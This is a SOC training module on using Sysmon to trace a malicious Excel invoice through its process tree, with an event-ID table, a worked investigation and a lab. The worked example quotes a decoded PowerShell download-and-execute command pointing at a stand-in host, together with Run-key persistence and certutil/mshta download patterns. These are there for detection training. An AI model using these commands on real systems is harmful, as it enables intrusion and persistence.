---
id: m2-sysmon
lang: en
title: "Sysmon: seeing what processes do"
minutes: 180
outcomes:
  - "Explain what Sysmon adds beyond Security events and how its configuration decides what is logged."
  - "Read Sysmon events 1, 3, 11, 13 and 22 and follow parent-child process chains."
  - "Spot malicious behaviour in process trees: Office spawning shells, encoded PowerShell, persistence."
kit: "lil-soc@0.1.0"
signoff: {expert: "Alfred Semion Bockarie", date: 2026-12-18}
---

## Ticket

**From:** Wanjiru Kamau
**Subject:** The invoice that ran PowerShell

An Accra finance laptop opened an "invoice" yesterday. Endpoint alerts are noisy, but Sysmon is installed on that laptop. Follow the process tree from the moment Excel opened the file and tell me exactly what ran, what it connected to, and whether it set itself up to survive a reboot.

## Concept

**Sysmon** (System Monitor, part of Microsoft Sysinternals) is a free Windows service that logs detailed activity to `Microsoft-Windows-Sysmon/Operational`. What it logs is controlled by an XML **configuration**; community configurations (for example SwiftOnSecurity's and Olaf Hartong's sysmon-modular) are common starting points.

**Events you will use most**

| ID | Event | Why it matters |
|---|---|---|
| 1 | Process creation | Image, CommandLine, ParentImage, ParentCommandLine, User, hashes, ProcessGuid |
| 3 | Network connection | Image, DestinationIp, DestinationPort, DestinationHostname |
| 7 | Image (DLL) loaded | suspicious DLL loads (often filtered: noisy) |
| 8 | CreateRemoteThread | code injection |
| 10 | ProcessAccess | e.g. access to `lsass.exe` memory (credential theft) |
| 11 | File created | TargetFilename (droppers, staging) |
| 12 / 13 | Registry key created / value set | persistence such as Run keys |
| 22 | DNS query | QueryName, Image (which process asked) |

**ProcessGuid and ParentProcessGuid** link events reliably into a **process tree** (PIDs are reused; GUIDs are not).

**Suspicious patterns**

- Office applications (`WINWORD.EXE`, `EXCEL.EXE`) starting `cmd.exe`, `powershell.exe`, `wscript.exe`, `mshta.exe`, `rundll32.exe`.
- `powershell.exe -enc <base64>` or `-w hidden -nop`: encoded, hidden commands (decode the base64: it is UTF-16LE).
- Living-off-the-land binaries (LOLBins) such as `certutil -urlcache -f`, `bitsadmin`, `mshta http...` used to download.
- Persistence: `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` values (event 13), scheduled tasks (`schtasks /create`), new services.
- Network connections from processes that normally do not connect (event 3), DNS queries for unusual domains (event 22).

**Visual:** the linked view "Process tree" draws Excel → cmd → powershell → certutil as a tree; click any node to see its Sysmon events (network, files, registry) in a side panel.

## Watch it done

Wanjiru filters the laptop's Sysmon events after 10:41 by ProcessGuid chains:

1. Event 1: `EXCEL.EXE` → `cmd.exe /c powershell -nop -w hidden -enc SQBFAFgA...`.
2. She decodes the base64 (UTF-16LE): `IEX (New-Object Net.WebClient).DownloadString('http://cdn-invoices.example/a.ps1')`.
3. Event 22 then 3: powershell resolves `cdn-invoices.example` and connects to `203.0.113.88:80`.
4. Event 11: `C:\Users\ama\AppData\Roaming\syncsvc.exe` created; event 13: Run key value `SyncService` set to that path.
5. Event 1: `syncsvc.exe` starts, then event 3 every ~60 seconds to `203.0.113.88:443`.

Her conclusion: macro-launched downloader, persistence by Run key, probable C2 beacon. Isolate the laptop, block the IP and domain, hunt for the hash across KFL.

## Lab

The kit provides `SOC/S1/m2/accra-laptop-sysmon.jsonl` (about 8,000 Sysmon events over one workday) and `lil-check soc-tree` (prints a process tree from a ProcessGuid).

1. Find every process whose parent is an Office application. Record image, command line and time.
2. Build the full tree from the first suspicious process. Decode any encoded commands (`python3 -c` with `base64.b64decode(...).decode('utf-16-le')`).
3. List the network destinations, DNS names, files created and registry persistence linked to the tree.
4. Write `SOC/S1/m2/findings.md`: what happened, the evidence (event IDs, times, GUIDs), indicators (hashes, domain, IP, path, registry value), and three recommended actions.
5. Run `lil-check soc-s1-m2`.

## Your variation

The Sysmon configuration on the Lagos laptops excludes event 3 for `powershell.exe` "to reduce noise". Write two sentences on the trade-off and what you would propose instead.

## Check

Answer the questions in this Mission's check.

## Workplace note

Sysmon is widely deployed as a free complement to EDR, and its event IDs are the vocabulary of many public detection rules, including Sigma (Module S3). Tuning the configuration is ongoing SOC work: every exclusion is a blind spot you choose deliberately.

*Never run real malware samples on your own machine. All LIL datasets are logs only; no malicious files are provided.*
